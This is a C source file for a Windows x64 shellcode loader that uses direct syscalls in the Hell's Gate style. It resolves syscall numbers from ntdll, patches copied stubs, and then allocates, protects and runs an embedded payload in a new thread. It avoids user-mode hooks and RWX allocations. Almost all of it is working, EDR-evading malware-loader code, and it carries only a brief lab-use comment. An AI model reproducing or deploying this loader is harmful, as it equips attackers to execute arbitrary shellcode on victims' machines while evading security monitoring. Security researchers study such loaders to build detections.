/* ===========================================================================
 * loader.c - direct-syscall shellcode loader (x64, Windows)
 * ---------------------------------------------------------------------------
 * Execution path:
 *   1. Allocate a private RW region and copy the read-only stub templates
 *      from .text into it.
 *   2. Resolve each gate's SSN from ntdll and patch the SSN into the COPY
 *      at offset +5. The templates in .text are never written to.
 *   3. Flip the stub copy to RX.
 *   4. Call through the patched copies:
 *        NtAllocateVirtualMemory(sec=RW)  -> shellcode landing zone
 *        copy the payload
 *        NtProtectVirtualMemory(sec=RX)   -> flip W^X, no RWX allocation
 *        NtCreateThreadEx                 -> execute
 *        NtWaitForSingleObject, NtClose
 *
 * Why the copy: patching in place writes to .text (RX) and faults with
 * 0xC0000005. Putting the stubs in an RWX PE section makes Windows refuse to
 * load the binary at all. A separately allocated RW->RX buffer avoids both.
 *
 * Lab use only: CADMUS-MARE07 detonation host (wvvm).
 * ======================================================================== */
#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include "hellsgate.h"
#include "payload.h"

/* ---- stub templates, emitted contiguously by syscalls.asm --------------- */
extern BYTE StubBlockStart[];
extern BYTE StubBlockEnd[];

#define STUB_COUNT  5
static const int STUB_SIZE = 11;   /* mov r10,rcx | mov eax,imm32 | syscall | ret */

/* ---- raw NT prototypes: we call through pointers, never by symbol -------- */
typedef NTSTATUS (NTAPI *pNtAllocateVirtualMemory)(HANDLE, PVOID *, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS (NTAPI *pNtProtectVirtualMemory)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtCreateThreadEx)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS (NTAPI *pNtWaitForSingleObject)(HANDLE, BOOLEAN, PLARGE_INTEGER);
typedef NTSTATUS (NTAPI *pNtClose)(HANDLE);

/* ---- memory constants (raw values, no header dependency) ---------------- */
#define MEM_COMMIT_RESERVE_  0x3000u
#define PAGE_READWRITE_      0x04u
#define PAGE_EXECUTE_READ_   0x20u
#define THREAD_ALL_ACCESS_   0x1FFFFFu

int main(void)
{
    printf("[*] payload: %u bytes\n", (unsigned)PAYLOAD_LEN);

    /* ---- 1. private RW copy of the stub templates ---------------------- */
    const SIZE_T block_len = (SIZE_T)(StubBlockEnd - StubBlockStart);
    if (block_len != (SIZE_T)(STUB_COUNT * STUB_SIZE)) {
        printf("[-] stub block is %zu bytes, expected %d\n",
               (size_t)block_len, STUB_COUNT * STUB_SIZE);
        return 1;
    }

    BYTE *stubs = (BYTE *)VirtualAlloc(NULL, block_len,
                                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!stubs) { printf("[-] VirtualAlloc for stubs failed\n"); return 1; }
    memcpy(stubs, StubBlockStart, block_len);
    printf("[+] stub copy @ %p (%zu bytes, RW)\n", (void *)stubs, (size_t)block_len);

    /* ---- 2. resolve + patch the copy ----------------------------------- */
    static const char *names[STUB_COUNT] = {
        "NtAllocateVirtualMemory",
        "NtProtectVirtualMemory",
        "NtCreateThreadEx",
        "NtWaitForSingleObject",
        "NtClose",
    };

    for (int i = 0; i < STUB_COUNT; i++) {
        int ssn = resolve_ssn(names[i]);
        if (ssn < 0) {
            printf("[-] %s: SSN not resolved (hooked or missing)\n", names[i]);
            fflush(stdout);
            return 1;
        }
        /* patch in the WRITABLE copy, not in .text */
        if (!patch_stub(stubs + (i * STUB_SIZE), ssn)) {
            printf("[-] %s: patch failed\n", names[i]);
            return 1;
        }
        printf("[+] %-32s SSN=0x%03X\n", names[i], ssn);
    }

    /* ---- 3. flip the stub copy to RX before executing it --------------- */
    DWORD oldp = 0;
    if (!VirtualProtect(stubs, block_len, PAGE_EXECUTE_READ, &oldp)) {
        printf("[-] VirtualProtect(stubs) failed: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] stub copy RX\n");

#define STUB(i) ((BYTE *)stubs + ((i) * STUB_SIZE))
    pNtAllocateVirtualMemory   NtAlloc =
        (pNtAllocateVirtualMemory)(void *)STUB(0);
    pNtProtectVirtualMemory    NtProtect =
        (pNtProtectVirtualMemory)(void *)STUB(1);
    pNtCreateThreadEx          NtCreateThread =
        (pNtCreateThreadEx)(void *)STUB(2);
    pNtWaitForSingleObject     NtWait =
        (pNtWaitForSingleObject)(void *)STUB(3);
    pNtClose                   NtCloseFn =
        (pNtClose)(void *)STUB(4);

    /* ---- 4. allocate, copy, protect, execute --------------------------- */
    PVOID  base = NULL;
    SIZE_T size = PAYLOAD_LEN;
    NTSTATUS st = NtAlloc((HANDLE)-1, &base, 0, &size,
                          MEM_COMMIT_RESERVE_, PAGE_READWRITE_);
    if (st < 0 || !base) {
        printf("[-] NtAllocateVirtualMemory: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] RW region @ %p (%zu bytes)\n", base, (size_t)size);

    for (SIZE_T i = 0; i < PAYLOAD_LEN; i++)
        ((PBYTE)base)[i] = payload[i];

    PVOID  prot_addr = base;
    SIZE_T prot_len  = PAYLOAD_LEN;
    ULONG  old_prot  = 0;
    st = NtProtect((HANDLE)-1, &prot_addr, &prot_len, PAGE_EXECUTE_READ_, &old_prot);
    if (st < 0) {
        printf("[-] NtProtectVirtualMemory: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] RX region @ %p (old prot 0x%lX)\n", base, (unsigned long)old_prot);

    HANDLE hThread = NULL;
    st = NtCreateThread(&hThread, THREAD_ALL_ACCESS_, NULL, (HANDLE)-1,
                        base, NULL, 0, 0, 0, 0, NULL);
    if (st < 0 || !hThread) {
        printf("[-] NtCreateThreadEx: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] thread %p created\n", hThread);

    NtWait(hThread, FALSE, NULL);
    NtCloseFn(hThread);
    printf("[+] done\n");
    return 0;
}
